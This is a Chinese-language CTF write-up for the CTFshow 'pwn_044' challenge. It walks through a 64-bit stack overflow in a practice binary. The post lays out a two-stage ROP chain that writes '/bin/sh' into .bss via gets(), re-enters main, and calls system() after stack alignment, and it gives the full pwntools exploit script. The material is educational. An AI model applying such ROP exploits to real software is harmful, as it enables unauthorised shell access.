---
title: "CTFshow PWN 入门 pwn_044（64位栈溢出：gets 写入 .bss + 二次溢出）"
date: "2026-12-08"
category: "Pwn"
platform: "CTFshow"
tags: ["Pwn", "栈溢出", "ROP", "64位", "bss段", "二次溢出"]
summary: "64 位程序既没有 \"/bin/sh\" 也没有替代字符串；通过 pop rdi ; ret 配合 gets(buf2) 将 \"/bin/sh\" 写入 .bss 并跳回 main，再经由 ret 栈对齐后调用 system(buf2) 获取 shell。"
attachments:
  - file: "files/pwn"
    title: "题目附件 pwn"
    note: "ELF 可执行文件"
  - file: "files/exp.py"
    title: "EXP 脚本"
    note: "pwntools 解题脚本"
---

## 题目信息

- **题目名称**：`pwn_044`
- **题目来源**：CTFshow — PWN — 入门（`03_栈溢出`）
- **题面描述**：64 位的 `system()`；但是好像没 `"/bin/sh"`，上面的办法不行了，想想办法（`This time there is no replacement! How to do?`）
- **题目附件**：[📎 pwn](/assets/posts/ctfshow-pwn-044/files/pwn)

使用 `checksec pwn` 查看程序架构与保护机制：

![checksec 检查结果](/assets/posts/ctfshow-pwn-044/checksec.jpg)

- `Arch: amd64-64-little`：64 位小端序 ELF 可执行文件（通过 `RDI` 传递第 1 个参数）。
- `Stack: No canary found`：未开启 Canary 栈保护。
- `NX: NX enabled`：栈不可执行。
- `PIE: No PIE (0x400000)`：未开启地址随机化，PLT、`main` 与 `.bss` 段全局变量 `buf2` 地址固定。
- `Stripped: No`：保留符号表，可直接用 `ELF('./pwn')` 读取 `system`、`gets`、`main` 和 `buf2`。

## 解题步骤

### 1. 查找 ROP Gadgets

利用 `ROPgadget` 查找 `pop rdi ; ret` 与 `ret`：

![ROPgadget 查找 pop rdi 与 ret](/assets/posts/ctfshow-pwn-044/ropgadget.jpg)

- `pop_rdi = 0x00000000004007f3`：`pop rdi ; ret`，用于传递 64 位函数第 1 个参数；
- `ret = 0x00000000004004fe`：单独的 `ret` 指令，用于在调用 `system()` 前调整 16 字节栈对齐。

### 2. 64 位两次溢出的核心细节

本题是上一题 `pwn_043`（32 位）的 **64 位版本**，同样存在 `gets`、`system` 和可写 `.bss` 变量 `buf2`，但传参方式与栈对齐要求发生了变化：

1. **为什么 32 位写法不行了？**
   32 位使用 cdecl 栈传参，参数直接跟在返回地址后面；而 64 位（System V ABI）第 1 个参数必须放进 **`RDI` 寄存器**，因此无论是调 `gets(buf2)` 还是调 `system(buf2)`，都需要先执行 `pop rdi ; ret` 把 `buf2_addr` 弹入 `RDI`。
2. **第一次溢出（`payload1`）：写入 `"/bin/sh"` 并跳回 `main`**
   ```text
   [ 18 字节填充 ('a' * 18) ] -> 覆盖局部缓冲区与 Saved RBP（offset = 18）
   [ p64(pop_rdi)           ] -> 弹出 buf2_addr 到 RDI
   [ p64(buf2_addr)         ]
   [ p64(gets_plt)          ] -> 执行 gets(buf2)，读入紧随其后发送的 b'/bin/sh'
   [ p64(main_addr)         ] -> gets() 返回后跳回 main，重新等待输入
   ```
   `gets` 读取到 `b'/bin/sh'` 并写入固定可写的 `.bss` 段 `buf2` 后，返回 `main` 重新打印横幅与 `get system parameter!`，触发第二次输入机会。
3. **第二次溢出（`payload2`）：栈对齐后调用 `system(buf2)`**
   ```text
   [ 18 字节填充 ('a' * 18) ] -> 再次覆盖到返回地址
   [ p64(ret)               ] -> 额外 ret 调整 RSP 偏移 8 字节，满足 16 字节栈对齐
   [ p64(pop_rdi)           ] -> 将 buf2_addr 弹入 RDI
   [ p64(buf2_addr)         ]
   [ p64(system_plt)        ] -> 调用 system(buf2) 执行 "/bin/sh"
   ```
   在 `system` 前加上 `p64(ret)`（`0x4004fe`），可保证进入 `system()` 时 `RSP % 16 == 8`，避免 glibc `system()` 内部执行 `movaps` 时因栈未对齐触发段错误。

### 3. EXP 与运行结果

```python
from pwn import *

p = process('./pwn')
elf = ELF('./pwn')
offset = 18
system_plt = elf.plt['system']
gets_plt = elf.plt['gets']
main_addr = elf.symbols['main']
buf2_addr = elf.symbols['buf2']

pop_rdi = 0x00000000004007f3
ret = 0x00000000004004fe

payload1 = b'a' * offset + p64(pop_rdi) + p64(buf2_addr) + p64(gets_plt) + p64(main_addr)
p.sendline(payload1)
p.sendline(b'/bin/sh')

payload2 = b'a' * offset + p64(ret) + p64(pop_rdi) + p64(buf2_addr) + p64(system_plt)
p.sendline(payload2)
p.interactive()
```

本地运行 `python3 exp.py` 可以看到程序两次输出 `CTFshow` 横幅与 `get system parameter!`，随后成功执行 `ls` 拿到 shell：

![本地运行 exp.py 成功拿到 shell](/assets/posts/ctfshow-pwn-044/exp-run.jpg)

## 复盘

- 64 位下没有现成 `"/bin/sh"` 时的通用套路：`pop rdi ; ret` + `buf2` + `gets@plt` + `main` 完成写字符串并重入，第二次再用 `ret`（栈对齐）+ `pop rdi ; ret` + `buf2` + `system@plt` 拿 shell。
- 如果 `gets` 本身在部分 glibc 版本里也遇到 16 字节对齐问题，同样可以在 `payload1` 最前面加一个 `p64(ret)` 解决。
